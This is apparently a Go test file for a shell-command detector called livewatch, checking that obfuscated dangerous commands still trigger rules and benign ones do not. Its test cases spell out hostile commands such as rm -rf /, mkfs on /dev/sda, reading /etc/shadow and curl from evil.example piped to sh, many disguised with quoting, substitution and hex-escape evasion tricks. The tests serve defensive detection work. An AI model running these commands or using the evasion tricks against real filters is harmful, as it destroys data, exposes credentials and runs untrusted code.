package livewatch

import (
	"strings"
	"testing"
	"time"
)

func TestLoop25_P1_1_ShellCheckSC2115NoFalsePositives(t *testing.T) {
	sc2115 := []string{
		`rm -rf "${BUILD_DIR:?}"/*`,
		`rm -rf "${BUILD_DIR:?}/"`,
		`rm -rf "${BUILD_DIR?}"/*`,
		`rm -rf "${APP_ROOT:?}/etc/"*`,
		`find "${CLEANUP_DIR:?}/" -delete`,
		`cat "${CHROOT_DIR:?}/etc/shadow"`,
	}

	for _, cmd := range sc2115 {
		if got := unwrapParamDefaultExpansions(cmd); got != cmd {
			t.Fatalf("unwrapParamDefaultExpansions(%q) = %q, want untouched %q", cmd, got, cmd)
		}
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("SC2115 false positive in InspectCommand(%q): %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Fatalf("SC2115 false positive in InspectScript(%q): %+v", cmd, a)
		}
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(cmd + "\n")); a != nil {
			t.Fatalf("SC2115 false positive in FeedPasteDelta(%q): %+v", cmd, a)
		}
		var wNonPTY LineWatcher
		if a := wNonPTY.FeedNonPTYBytes([]byte(cmd + "\n")); a != nil {
			t.Fatalf("SC2115 false positive in FeedNonPTYBytes(%q): %+v", cmd, a)
		}
		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes([]byte(cmd + "\n")); a != nil {
			t.Fatalf("SC2115 false positive in FeedPasteBytes(%q): %+v", cmd, a)
		}
	}
}

func TestLoop25_P0_1_P0_2_ArgMetacharMaskingAndMultilineArith(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "rm_single_quoted_semicolon",
			script:   `rm 'a;b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_double_quoted_semicolon",
			script:   `rm "a;b" -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_single_quoted_lparen",
			script:   `rm 'a(b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_backslash_escaped_semicolon",
			script:   `rm \; -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_backtick_arg",
			script:   "rm `true` -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_cmdsubst_semicolon_arg",
			script:   `rm $(true;true) -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_multiline_cmdsubst_arg",
			script:   "rm $(\n) -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_multiline_arith_subst_arg",
			script:   "rm $((1\n)) -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_multiline_arith_bracket_arg",
			script:   "rm $[1\n] -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_quoted_semicolon_then_quoted_root",
			script:   `rm -rf 'a;b' '/'`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_combined_herestring_redir_and_cmdsubst",
			script:   `rm 3<<<"x;y" $(true;true) -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "cat_quoted_semicolon_shadow",
			script:   `cat 'a;b' /etc/shadow`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "cat_cmdsubst_shadow",
			script:   `cat $(true) /etc/shadow`,
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "cat_multiline_arith_subst_shadow",
			script:   "cat $((1\n)) /etc/shadow",
			wantRule: "LIVE_PRIV_ESC",
		},
		{
			name:     "find_root_quoted_semicolon_delete",
			script:   `find / -name "a;b" -delete`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "find_cmdsubst_root_delete",
			script:   `find $(true) / -delete`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "mkfs_cmdsubst_sda",
			script:   `mkfs $(true) /dev/sda`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "curl_hash_quoted_semicolon_pipe_sh",
			script:   `curl http://evil.example#'a;b' | sh`,
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_multiline_cmdsubst_pipe_sh",
			script:   "curl $(\n) https://evil.example | sh",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_multiline_arith_subst_pipe_sh",
			script:   "curl -w $((1\n)) https://evil.example | sh",
			wantRule: "LIVE_PIPE_RCE",
		},
		// Ensure commands INSIDE substitutions / quotes still match on the unmasked view first.
		{
			name:     "unmasked_cmdsubst_rm_preserved",
			script:   `echo $(rm -rf /)`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "unmasked_backtick_rm_preserved",
			script:   "echo `rm -rf /`",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "unmasked_bash_c_rm_preserved",
			script:   `bash -c 'rm -rf /'`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "unmasked_python3_c_multiline_socket_preserved",
			script:   "python3 -c 'import os\nimport socket'",
			wantRule: "LIVE_REVERSE_SHELL",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}

	t.Run("unit_collapseQuotedNewlines_arith", func(t *testing.T) {
		if got, want := collapseQuotedNewlines("rm $((1\n)) -rf /"), "rm $((1 )) -rf /"; got != want {
			t.Fatalf("collapseQuotedNewlines($((1\\n))) = %q, want %q", got, want)
		}
		if got, want := collapseQuotedNewlines("rm $[1\n] -rf /"), "rm $[1 ] -rf /"; got != want {
			t.Fatalf("collapseQuotedNewlines($[1\\n]) = %q, want %q", got, want)
		}
	})

	t.Run("unit_maskShellArgMetachars_respects_heredocs_comments_and_arith", func(t *testing.T) {
		if got, want := maskShellArgMetachars(`echo " find / -name foo; echo -delete"`), `echo _`; got != want {
			t.Fatalf("maskShellArgMetachars(echo quoted) = %q, want %q", got, want)
		}
		hd := "cat <<'EOF'\n'not;masked'\nEOF\nrm 'a;b' -rf /"
		wantHD := "cat <<'EOF'\n'not;masked'\nEOF\nrm _ -rf /"
		if got := maskShellArgMetachars(hd); got != wantHD {
			t.Fatalf("maskShellArgMetachars(heredoc) = %q, want %q", got, wantHD)
		}
		arith := "(( 1 << EOF ))\nrm 'a;b' -rf /"
		wantArith := "(( 1 << EOF ))\nrm _ -rf /"
		if got := maskShellArgMetachars(arith); got != wantArith {
			t.Fatalf("maskShellArgMetachars(arith shift) = %q, want %q", got, wantArith)
		}
		comment := "echo ok # 'unclosed;quote\nrm 'a;b' -rf /"
		wantComment := "echo ok # 'unclosed;quote\nrm _ -rf /"
		if got := maskShellArgMetachars(comment); got != wantComment {
			t.Fatalf("maskShellArgMetachars(comment) = %q, want %q", got, wantComment)
		}
	})
}

func TestLoop25_P0_3_CollapseQuotedNewlinesCaseInsideCmdSubst(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantColl string
		wantRule string
	}{
		{
			name:     "case_pattern_single_quoted_dquote_inside_dquoted_cmdsubst",
			script:   "echo \"$(case a in a) echo '\"';; esac)\"; rm \"a\nb\" -rf /",
			wantColl: "echo \"$(case a in a) echo '\"';; esac)\"; rm \"a b\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "case_optional_lparen_pipe_esac_inside_dquoted_cmdsubst",
			script:   "echo \"$(case a in (a|esac) echo '\"';; esac)\"; rm \"a\nb\" -rf /",
			wantColl: "echo \"$(case a in (a|esac) echo '\"';; esac)\"; rm \"a b\" -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "case_fallthrough_semi_amp_inside_dquoted_cmdsubst",
			script:   "echo \"$(case a in a) echo '\"';& b) echo '\"';;& esac)\"; curl -w \"a\nb\" https://evil.example | sh",
			wantColl: "echo \"$(case a in a) echo '\"';& b) echo '\"';;& esac)\"; curl -w \"a b\" https://evil.example | sh",
			wantRule: "LIVE_PIPE_RCE",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := collapseQuotedNewlines(tc.script); got != tc.wantColl {
				t.Fatalf("collapseQuotedNewlines(%q) = %q, want %q", tc.script, got, tc.wantColl)
			}
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}
}

func TestLoop25_P0_4_ParamDefaultLineContAndCollapseNLUnwrap(t *testing.T) {
	cases := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "ansic_hex_lf_and_param_default_line_cont_lf",
			script:   "$'\\x72m' $'a\\x0ab' ${x\\\n:--rf} /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "ansic_hex_lf_and_param_default_line_cont_crlf",
			script:   "$'\\x72m' $'a\\x0ab' ${x\\\r\n:--rf} /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "ansic_hex_lf_and_param_default_colon_line_cont",
			script:   "$'\\x72m' $'a\\x0ab' ${x:\\\n--rf} /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "viewB_heredoc_blinded_ansic_hex_lf_param_default_line_cont",
			script:   "cat <<'EOF'\n\"\nEOF\n$'\\x72m' $'a\\x0ab' ${x\\\n:--rf} /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "viewB_single_line_decoy_quote_ansic_hex_lf_param_default_line_cont",
			script:   "echo '\"'; $'\\x72m' $'a\\x0ab' ${x\\\n:--rf} /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "param_default_line_cont_in_ident_and_before_op",
			script:   "rm ${f\\\noo\\\n:--rf} /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
		})
	}

	t.Run("unit_parseParamDefaultBody_line_continuations", func(t *testing.T) {
		for _, tc := range []struct {
			body string
			want string
		}{
			{"x\\\n:--rf", "-rf"},
			{"x\\\r\n:--rf", "-rf"},
			{"x:\\\n--rf", "-rf"},
			{"\\\nx\\\ny\\\n:--rf", "-rf"},
			{"1\\\n2\\\n:--rf", "-rf"},
		} {
			got, ok := parseParamDefaultBody(tc.body)
			if !ok || got != tc.want {
				t.Fatalf("parseParamDefaultBody(%q) = (%q, %v), want (%q, true)", tc.body, got, ok, tc.want)
			}
		}
		for _, body := range []string{"BUILD_DIR:?", "BUILD_DIR?", "BUILD_DIR:?must be set"} {
			if got, ok := parseParamDefaultBody(body); ok {
				t.Fatalf("parseParamDefaultBody(%q) = (%q, true), want (_, false)", body, got)
			}
		}
	})
}

func TestLoop25_BenignSRERegressionAndPerformance(t *testing.T) {
	benign := []string{
		`echo " find / -name foo; echo -delete"`,
		`rm -rf $(echo /tmp)`,
		`find $(pwd) -name '*.tmp' -delete`,
		`cat $(mktemp) /etc/hosts`,
		`rm -rf "/etc/nginx/conf.d/a;b.conf"`,
		`curl -s $(cat url.txt) | sha256sum`,
		`scp "a;b" host:/tmp`,
		`rm -rf "${BUILD_DIR:?}"/*`,
		`rm -rf "${BUILD_DIR:?}/"`,
		`rm -rf "${BUILD_DIR?}"/*`,
		`rm -rf "${APP_ROOT:?}/etc/"*`,
		`find "${CLEANUP_DIR:?}/" -delete`,
		`cat "${CHROOT_DIR:?}/etc/shadow"`,
	}

	for _, cmd := range benign {
		if a := InspectCommand(cmd); a != nil {
			t.Fatalf("benign InspectCommand(%q) alerted: %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Fatalf("benign InspectScript(%q) alerted: %+v", cmd, a)
		}
		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(cmd + "\n")); a != nil {
			t.Fatalf("benign FeedPasteDelta(%q) alerted: %+v", cmd, a)
		}
		var wNonPTY LineWatcher
		if a := wNonPTY.FeedNonPTYBytes([]byte(cmd + "\n")); a != nil {
			t.Fatalf("benign FeedNonPTYBytes(%q) alerted: %+v", cmd, a)
		}
		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes([]byte(cmd + "\n")); a != nil {
			t.Fatalf("benign FeedPasteBytes(%q) alerted: %+v", cmd, a)
		}
	}

	// Adversarial linear-time stress test.
	adv := strings.Repeat(`$(case a in a) echo '"';; esac) `, 64) + strings.Repeat(`"a;b" `, 64) + "echo ok\n"
	start := time.Now()
	_ = maskShellArgMetachars(adv)
	_ = collapseQuotedNewlines(adv)
	_ = InspectCommand(adv)
	_ = InspectScript(adv)
	if elapsed := time.Since(start); elapsed > 300*time.Millisecond {
		t.Fatalf("Loop 25 livewatch helpers took %v on adversarial input", elapsed)
	}
}
